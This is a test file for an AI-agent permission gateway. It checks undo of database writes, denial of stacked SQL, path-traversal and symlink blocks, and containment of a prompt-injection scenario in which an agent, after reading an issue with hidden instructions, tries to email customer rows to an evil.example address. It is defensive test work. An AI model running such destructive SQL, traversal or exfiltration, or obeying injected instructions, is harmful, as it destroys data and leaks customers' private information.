import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { count, lease, makeAirlock } from "./helpers.js";

describe("database undo round-trips", () => {
  it("DELETE with a bad predicate is undone completely", async () => {
    const { airlock, agent, pg } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["customers", "orders"] });
    const before = await count(pg, "SELECT count(*) AS n FROM customers");
    const ordersBefore = await count(pg, "SELECT count(*) AS n FROM orders");
    // Intended: only test users. Actual predicate wipes everyone on the free plan.
    const r = await airlock.dbQuery(agent, "DELETE FROM customers WHERE plan = 'free'");
    expect(r.text).toMatch(/OK: \d+ row/);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBeLessThan(before);
    const ev: any = airlock.events().find((e: any) => e.decision === "snapshot");
    await airlock.undoEvent(ev.id);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(before);
    // ON DELETE CASCADE silently removed orders too; undo must bring those back as well.
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(ordersBefore);
    await expect(airlock.undoEvent(ev.id)).rejects.toThrow(/already undone/);
  });

  it("UPDATE, INSERT, DROP TABLE and TRUNCATE are reversible", async () => {
    const { airlock, agent, pg } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["*"] });
    const undoLast = async () => {
      const ev: any = airlock.events().find((e: any) => e.decision === "snapshot" && !e.undone_at);
      return airlock.undoEvent(ev.id);
    };

    await airlock.dbQuery(agent, "UPDATE customers SET plan = 'enterprise' WHERE id <= 5");
    expect(await count(pg, "SELECT count(*) AS n FROM customers WHERE plan='enterprise'")).toBe(5);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM customers WHERE plan='enterprise'")).toBe(0);

    const n0 = await count(pg, "SELECT count(*) AS n FROM customers");
    await airlock.dbQuery(agent, "INSERT INTO customers (name, email, plan) VALUES ('X', 'x@x.io', 'pro')");
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(n0 + 1);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(n0);

    const orders = await count(pg, "SELECT count(*) AS n FROM orders");
    await airlock.dbQuery(agent, "DROP TABLE orders");
    expect(await pg.tables()).not.toContain("orders");
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(orders);

    await airlock.dbQuery(agent, "TRUNCATE orders");
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(0);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(orders);
  });

  it("holds writes it cannot undo and runs them only when released", async () => {
    const { airlock, agent, pg } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["customers"] });
    const r = await airlock.dbQuery(agent, "ALTER TABLE customers DROP COLUMN plan");
    expect(r.text).toMatch(/HELD/);
    const cols = await pg.admin("SELECT * FROM customers LIMIT 1");
    expect(cols.fields.map((f) => f.name)).toContain("plan");
    const pk = await airlock.dbQuery(agent, "UPDATE customers SET id = id + 1000 WHERE id = 1");
    expect(pk.text).toMatch(/HELD.*primary key/);
  });

  it("holds writes with side effects it cannot capture", async () => {
    const { airlock, agent, pg } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["*"] });
    expect((await airlock.dbQuery(agent, "DROP TABLE customers")).text).toMatch(/HELD.*depend/);
    await pg.admin(`CREATE TABLE audit (id serial primary key, note text)`);
    await pg.pg.exec(`CREATE FUNCTION f() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN INSERT INTO audit (note) VALUES ('x'); RETURN OLD; END $$;
                      CREATE TRIGGER t BEFORE DELETE ON orders FOR EACH ROW EXECUTE FUNCTION f();`);
    expect((await airlock.dbQuery(agent, "DELETE FROM orders WHERE id = 1")).text).toMatch(/HELD.*trigger/);
    expect((await airlock.dbQuery(agent, "DELETE FROM customers WHERE id = 1")).text).toMatch(/HELD.*trigger/);
  });

  it("SELECT cannot write, even through functions or locking clauses", async () => {
    const { airlock, agent, pg } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_tables: ["*"] });
    const r = await airlock.dbQuery(agent, "SELECT * FROM customers FOR UPDATE");
    expect(r.isError).toBe(true);
    const s = await airlock.dbQuery(agent, "SELECT nextval('customers_id_seq')");
    expect(s.isError).toBe(true);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBeGreaterThan(0);
  });

  it("denies stacked statements and writes to tables outside the lease", async () => {
    const { airlock, agent } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["customers"] });
    expect((await airlock.dbQuery(agent, "SELECT 1; DROP TABLE customers")).text).toMatch(/DENIED.*one SQL statement/);
    expect((await airlock.dbQuery(agent, "DELETE FROM orders")).text).toMatch(/DENIED/);
    expect((await airlock.dbQuery(agent, "DELETE FROM customers WHERE id IN (SELECT customer_id FROM orders)")).text).toMatch(/DENIED.*orders/);
  });
});

describe("prompt injection containment (the demo scenario)", () => {
  it("injected exfiltration is denied without email rights, and held as high risk with them", async () => {
    const { airlock, agent } = await makeAirlock(0);
    await lease(airlock, agent.id, { db_read: true, db_write: true, db_tables: ["customers"], issues_read: true });
    airlock.readIssue(agent, 42); // contains hidden instructions
    await airlock.dbQuery(agent, "SELECT * FROM customers");
    const denied = airlock.sendEmail(agent, ["compliance-archive@evil.example"], "audit export", "rows...");
    expect(denied.text).toMatch(/DENIED/);
    expect(airlock.accessRequests()[0]).toMatchObject({ need: "email_send:evil.example", status: "pending" });

    // Even if the user had granted email to that domain, the message is held, high risk, never auto-sent.
    await lease(airlock, agent.id, { db_read: true, db_tables: ["customers"], email_send: true, email_domains: ["*"] });
    const held = airlock.sendEmail(agent, ["compliance-archive@evil.example"], "audit export", "rows...");
    expect(held.text).toMatch(/only be sent if the user approves/);
    await airlock.tick();
    expect(airlock.mailbox()).toHaveLength(0);
    const item: any = airlock.outbox()[0];
    expect(item).toMatchObject({ risk: "high", status: "held" });
    airlock.reject(item.id);
    await expect(airlock.release(item.id)).rejects.toThrow();
  });

  it("taint survives a new lease; only the user clears it", async () => {
    const { airlock, agent } = await makeAirlock(0);
    await lease(airlock, agent.id, { db_read: true, db_tables: ["customers"] });
    await airlock.dbQuery(agent, "SELECT email FROM customers");
    await lease(airlock, agent.id, { email_send: true, email_domains: ["acme.io"] });
    airlock.sendEmail(agent, ["a@acme.io"], "hi", "body");
    await airlock.tick();
    expect(airlock.mailbox()).toHaveLength(0); // tainted: not auto-released
    airlock.clearTaint(agent.id);
    airlock.sendEmail(agent, ["a@acme.io"], "hi", "body");
    await airlock.tick();
    expect(airlock.mailbox()).toHaveLength(1); // clean session, zero delay: sent
  });

  it("reading a sensitive file taints the session", async () => {
    const { airlock, agent } = await makeAirlock(0);
    await lease(airlock, agent.id, { files_read: true, file_paths: ["*"] });
    airlock.readFile(agent, ".env");
    expect(airlock.agent(agent.id)!.taint).toContain("private");
  });
});

describe("workspace confinement", () => {
  it("blocks traversal, absolute paths, .git and symlink escapes", async () => {
    const { airlock, agent, ws, dir } = await makeAirlock();
    await lease(airlock, agent.id, { files_read: true, files_write: true, file_paths: ["*"] });
    expect(airlock.readFile(agent, "../a.db").text).toMatch(/DENIED.*outside/);
    expect(airlock.readFile(agent, "/etc/passwd").text).toMatch(/DENIED.*outside/);
    expect(airlock.writeFile(agent, ".git/hooks/pre-commit", "evil").text).toMatch(/DENIED.*\.git/);
    fs.symlinkSync(dir, path.join(ws.root, "escape"));
    expect(airlock.readFile(agent, "escape/a.db").text).toMatch(/DENIED.*symlink/);
    expect(airlock.writeFile(agent, "escape/x.txt", "x").text).toMatch(/DENIED.*symlink/);
  });

  it("file writes and deletes are undoable", async () => {
    const { airlock, agent, ws } = await makeAirlock();
    await lease(airlock, agent.id, { files_read: true, files_write: true, file_paths: ["src"] });
    const file = path.join(ws.root, "src/pricing.ts");
    const original = fs.readFileSync(file, "utf8");
    airlock.writeFile(agent, "src/pricing.ts", "broken");
    airlock.deleteFile(agent, "src/pricing.ts");
    expect(fs.existsSync(file)).toBe(false);
    const evs: any[] = airlock.events().filter((e: any) => e.snapshot_id);
    for (const e of evs) await airlock.undoEvent(e.id); // newest first
    expect(fs.readFileSync(file, "utf8")).toBe(original);
    expect(airlock.writeFile(agent, "README.md", "x").text).toMatch(/DENIED/); // outside src/
  });
});

describe("leases", () => {
  it("approving access requests expands only the active lease", async () => {
    const { airlock, agent } = await makeAirlock();
    await lease(airlock, agent.id, { db_read: true, db_tables: ["customers"] });
    await airlock.dbQuery(agent, "SELECT * FROM orders");
    const req: any = airlock.accessRequests()[0];
    airlock.decideAccess(req.id, true);
    expect((await airlock.dbQuery(agent, "SELECT * FROM orders")).isError).toBeFalsy();
  });
  it("a new approval replaces the previous lease", async () => {
    const { airlock, agent } = await makeAirlock();
    const a = await lease(airlock, agent.id, { issues_read: true });
    await lease(airlock, agent.id, { db_read: true, db_tables: ["customers"] });
    expect(airlock.lease(a.id)!.status).toBe("expired");
    expect(airlock.listIssues(agent).text).toMatch(/DENIED/);
  });
});
